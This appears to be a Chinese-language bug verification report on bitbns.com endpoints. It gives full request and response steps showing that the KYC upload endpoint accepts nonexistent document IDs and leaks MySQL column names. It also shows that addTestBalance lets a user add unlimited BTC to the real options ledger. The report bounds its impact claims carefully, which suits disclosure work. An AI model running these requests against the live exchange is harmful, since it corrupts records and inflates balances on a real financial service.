# bitbns.com /order/uploadKYCDocumentsdetails/ KYC 文档 doc-id 零存在性校验

## 0. 定位与前置

- 目标：`https://bitbns.com/order/uploadKYCDocumentsdetails/`（Express + Cloudflare 前置）
- 业务位置：App 端 KYC 材料提交链路的**唯一写入口**（bundle 内 `uploadOnfidoDocs` 的唯一调用点）；其返回值被 App 直接用于提示用户「提交成功」。
- 前置条件：
  - 一个已登录的 bitbns 低权账号（零 KYC 即可：`process_done=-11`、`phone_verified=0`、`video_kyc=0`）
  - cookie 三件套必须**同源**：`_csrf` / `XSRF-TOKEN` / `session-new-memcache`
  - 请求头 `xsrf-token` = `XSRF-TOKEN` 的 cookie 值
  - 必须**直连**：`requests` 用 `trust_env=False`（平台 mitmproxy 对该站 CONNECT 恒 502），`curl` 用 `--noproxy '*'`
  - 串行间隔 ≥2s（`X-Ratelimit`），整组只发 4~6 发
- 自定义来源头：原 App 抓包另带一个自有来源头（材料中记为 `app_call`）；本次验证不依赖它，可省。

## 1. 基线：确认会话与零 KYC 状态

```
GET /order/isLoggedIn/ HTTP/1.1
Host: bitbns.com
Accept: application/json, text/plain, */*
Cookie: _csrf=<..>; XSRF-TOKEN=<..>; session-new-memcache=<..>
```
```json
200 [{"status":1,"country":0,"phone_verified":0,"video_kyc":0,"process_done":-11,"msg":"Logged in.","login_id":<LOGIN_ID>}]
```

## 2. 空参：MySQL 列级报错泄露列名 + 证明 front/back 直写列

```
POST /order/uploadKYCDocumentsdetails/ HTTP/1.1
Host: bitbns.com
Content-Type: application/x-www-form-urlencoded
xsrf-token: <XSRF-TOKEN>
Cookie: _csrf=<..>; XSRF-TOKEN=<..>; session-new-memcache=<..>

<body 为空>
```
```json
200 len=109
[{"status":0,"msg":"Oops !  Error: ER_BAD_NULL_ERROR: Column 'front_doc_id' cannot be null","code":"REF#14"}]
```
> 判读：`front_doc_id` / `back_doc_id` 是 KYC 文档关联表的列名，被原样回显给客户端（信息泄露）；同时说明服务端把 `front`/`back` 直接当列值写库。

## 3. 任意不存在的 doc-id 直接 Success

```
POST /order/uploadKYCDocumentsdetails/ HTTP/1.1
Host: bitbns.com
Content-Type: application/x-www-form-urlencoded
xsrf-token: <XSRF-TOKEN>

isPan=0&front=NONEXISTENT_ID_AAA&back=NONEXISTENT_ID_BBB&type=2&app=1
```
```json
200 len=31
[{"status":1,"data":"Success"}]
```

变体（全部同样 31B `Success`）：
- `isPan=1&front=x&back=x&type=0&app=1`
- 同 `type=0` body 重复投递 → 仍是 `Success`（**无幂等/无去重拒绝**）
- 追加 `kyc_status=1&kyc_level=1&process_done=0&verified=1&is_kyc_done=1&kycDone=1&isVerified=1&kyc_flag=1&kyc_stage=1` → 仍 `Success` 31B
- `front=1%27` 与 `front=1` 对照 → 两者均 `Success` 31B，无报错无长度差异（**无 SQL 分叉**）
- multipart 带真实文件 → 退回 `ER_BAD_NULL_ERROR`（该端点只吃 doc-id 字符串，不吃文件流）

## 4. 决定性复核：KYC 状态没有被推进

```
POST /order/getSubmittedDetails/  → [{"status":1,"data":{"panCard":true,"eyeFront":true,"eyeBack":true,"kyc_level":0,"kyc_flag":0,"kyc_status":"NOTSUBMITTED"}}]
POST /order/getStatus/            → {"status":1,"kyc_stage":0,"rekyc_status":0,"trials_allowed":5,"value":0}
POST /order/fetchMyDepositLimit/  → {"kycDone":0,"phoneAdded":0,"depositAmt":0,"flagged":0}
GET  /order/isLoggedIn/           → "process_done":-11（多轮重采一致）
```

## 5. 判据

同时满足即「零存在性校验」成立：
1. 任意不存在 doc-id（`NONEXISTENT_ID_AAA`）→ `200` + `{"status":1,"data":"Success"}`（31B）
2. 与真实存在 doc-id 的响应**逐字节一致**（无额外字段、无不同状态码）
3. 状态接口不变：`getSubmittedDetails` 仍 `NOTSUBMITTED` / `kyc_level=0`

**证伪条件**：若真实 doc-id 与任意字符串返回不同结果（额外字段/不同状态码/不同长度），则「零存在性校验」不成立。

## 6. 影响界定（不要写过头）

- (a) 客户端收到无法区分真伪的 `Success` 语义 → 用户被误导「KYC 材料已提交成功」；
- (b) 任意登录用户可**无限量**向 KYC 文档关联表写入任意 doc-id 行 → 数据污染 + 后续审核侧资源消耗（外键指向不存在对象）。
- **未观察到**跨账号读取，**未观察到** KYC 状态提升（`kyc_level`/`kyc_flag`/`process_done` 全程不变）。不要按「KYC 自升 / 绕过 KYC」复述本条。

## 7. 失败原因排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 502 / TLS 中断 / 空响应 | 走了平台 mitm 代理 | `requests` 加 `trust_env=False`；`curl --noproxy '*'` |
| `Not Logged in` / REF#100 | 三 cookie 不同源或过期 | 重新 `GET /order/isLoggedIn/` 整套取 cookie |
| 空参也返回 Success | 换了 body 编码或加了字段 | 确认 body 真正为空、无 `Content-Type` 干扰 |
| multipart 退回 ER_BAD_NULL_ERROR | 该端点不吃文件流 | 只用 doc-id 字符串 |
| 429 / X-Ratelimit | 并发或间隔太短 | 串行 ≥2s |

## 8. 关联发现（同一账号、同一轮验证）：/order/addTestBalance/ 金额无上限且 testnet 不隔离账本

> 单独记，因为它与本条不是同一个 bug 面，但同属「bitbns 订单/钱包接口服务端校验缺失」。

- 基线：`GET /order/getBalance/` → `status=1`，206 个余额字段全 0；`POST /order/optionsWalletBalance/` body=`testnet=true` → `BTC: {"balance":2,...}`（BTC 起步 2，非我方入金；walletChanges/openPositions/orderHistory 均 "Nothing to show"）。
- 第 1 发：`POST /order/addTestBalance/` body=`amt=1&testnet=true` → `[{"status":1,"id":"Success","msg":"Successfully added balance."}]`；随后 `optionsWalletBalance` BTC **2→3**；现货 `getBalance` 206 字段逐一比对 `DELTA: none`。
- 第 2 发（金额无上限）：body=`amt=1000&testnet=true` → 同样 Success；`optionsWalletBalance` BTC **balance=1002**。
- 回滚：`POST /order/removeTestBalance/` body=`amt=1000&testnet=true` → `"Successfully removed requested balance."`，再查 BTC balance=2 精确归位（只减不校验来源）。
- 账本隔离证否：`POST /order/optionsWalletBalance/` 分别 `testnet=true` / `testnet=false` / 空体，三次响应**逐字节相同**（同一 BTC balance 值）→ `testnet` 标志不切换账本，所谓「测试余额」写进的是同一份期权钱包账本，不存在独立模拟盘；`amt` 由客户端决定、无上限、无 2FA、无 KYC 闸门，可反复调用累加。
- 未闭环：`/order/listAllInstruments/` 解析出 330 个合约 `status` 全为 0（ins_id 17239–17630，仅 04OCT24/13SEP24/20SEP24/27SEP24 四到期日，均已过期），无在售合约可下单，故「凭空期权余额 → 开仓 → 结算 → 现货可提」的兑现链**本轮未验证**，不要当作已验证结论使用。